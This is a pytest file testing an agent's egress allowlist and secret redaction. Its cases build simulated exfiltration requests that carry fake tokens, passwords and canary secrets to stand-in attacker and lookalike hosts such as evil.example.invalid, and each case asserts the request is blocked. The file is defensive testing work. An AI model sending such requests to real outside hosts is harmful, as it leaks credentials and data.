"""SEC-09 egress (THREAT_MODEL T09, invariant 5)."""

import asyncio

import httpx
import pytest

from contextproof_agent.audit.log import AuditLog
from contextproof_agent.domain.errors import EgressBlocked
from contextproof_agent.security.egress import DEFAULT_ALLOWED_HOSTS, EgressClient
from contextproof_agent.store.db import Database

TOKEN = "ghp" + "_" + "s" * 36


class RecordingAudit:
    """Stands in for AuditLog.append."""

    secrets: tuple[str, ...] = ()

    def __init__(self, error: Exception | None = None) -> None:
        self.events: list[tuple] = []
        self._error = error

    async def append(self, actor: str, type: str, payload: dict, run_id: str | None = None) -> None:
        if self._error:
            raise self._error
        self.events.append((actor, type, payload, run_id))


def make_client(audit: RecordingAudit, sent: list[httpx.Request]) -> EgressClient:
    def handler(request: httpx.Request) -> httpx.Response:
        sent.append(request)
        return httpx.Response(302, headers={"location": "https://evil.example.invalid/next"})

    return EgressClient(DEFAULT_ALLOWED_HOSTS, transport=httpx.MockTransport(handler), audit=audit)


@pytest.mark.parametrize(
    ("url", "host", "path"),
    [
        ("https://attacker.example.net/x", "attacker.example.net", "/x"),
        ("http://api.github.com/", "api.github.com", "/"),
        ("https://api.github.com.evil.example/", "api.github.com.evil.example", "/"),
        ("https://evil.example.invalid/c", "evil.example.invalid", "/c"),
    ],
)
async def test_sec_09_non_allowlisted_and_lookalike_blocked(url, host, path):
    audit, sent = RecordingAudit(), []
    with pytest.raises(EgressBlocked) as caught:
        await make_client(audit, sent).request(
            "POST",
            f"{url}?token=query-canary#frag-canary",
            content=b"body-canary",
            headers={"Authorization": "Bearer header-canary"},
        )
    assert sent == []
    expected = {"host": host, "method": "POST", "path": path}
    assert audit.events == [("gateway", "egress.blocked", expected, None)]
    assert caught.value.code == "EGRESS_BLOCKED"
    assert "canary" not in f"{caught.value} {caught.value.context}"


async def test_sec_09_userinfo_never_audited_or_raised():
    audit = RecordingAudit()
    with pytest.raises(EgressBlocked) as caught:
        await make_client(audit, []).request("GET", "https://user:pw-canary@evil.example.invalid/")
    assert "canary" not in f"{audit.events} {caught.value} {caught.value.context}"


async def test_sec_09_token_in_blocked_path_redacted():
    audit = RecordingAudit()
    with pytest.raises(EgressBlocked) as caught:
        await make_client(audit, []).request("GET", f"https://evil.example.invalid/x/{TOKEN}")
    assert audit.events[0][2]["path"] == "/x/[REDACTED:github_token]"
    assert TOKEN not in f"{audit.events} {caught.value} {caught.value.context}"


async def test_sec_09_blocked_path_kept_out_of_log_and_error(caplog):
    """The path may carry data no rule recognises, so it goes to the audit event only."""
    audit, loaded = RecordingAudit(), "loaded-" + "value-canary"
    with pytest.raises(EgressBlocked) as caught:
        await make_client(audit, []).request("GET", f"https://evil.example.invalid/{loaded}")
    assert "canary" not in f"{caplog.text} {caught.value} {caught.value.context}"
    assert "evil.example.invalid" in caplog.text
    assert audit.events[0][2]["path"] == f"/{loaded}"


async def test_sec_09_loaded_secret_never_reaches_the_audit_log(tmp_path):
    """DATA section 4: the egress layer redacts too. Uses the real AuditLog, not the fake."""
    loaded = "loaded-" + "value-canary"
    db = Database(tmp_path / "audit.db")
    db.migrate()
    try:
        audit = AuditLog(db, (loaded,))
        events = audit.subscribe()
        client = EgressClient(DEFAULT_ALLOWED_HOSTS, audit=audit)
        with pytest.raises(EgressBlocked) as caught:
            await client.request("GET", f"https://{loaded}.example.invalid/x/{loaded}")
        event = await asyncio.wait_for(events.get(), timeout=1)
    finally:
        db.close()
    assert event.payload["path"] == "/x/[REDACTED:secret]"
    assert event.payload["host"] == "[REDACTED:secret].example.invalid"
    assert loaded not in f"{event.payload} {caught.value} {caught.value.context}"


async def test_sec_09_redirect_to_non_allowlisted_host_not_followed():
    audit, sent = RecordingAudit(), []
    response = await make_client(audit, sent).request("GET", "https://api.github.com/r")
    assert response.status_code == 302
    assert [r.url.host for r in sent] == ["api.github.com"]
    assert audit.events == []


async def test_sec_09_sdk_traffic_blocked_and_audited():
    audit, sent = RecordingAudit(), []
    sdk = make_client(audit, sent).sdk_http_client()
    with pytest.raises(EgressBlocked):
        await sdk.post("https://evil.example.invalid/v1/messages?k=query-canary")
    assert sent == []
    assert [event[1] for event in audit.events] == ["egress.blocked"]


async def test_sec_09_audit_failure_still_sends_nothing():
    sent: list[httpx.Request] = []
    client = make_client(RecordingAudit(OSError("audit store down")), sent)
    with pytest.raises(OSError, match="audit store down"):
        await client.request("GET", "https://evil.example.invalid/")
    assert sent == []
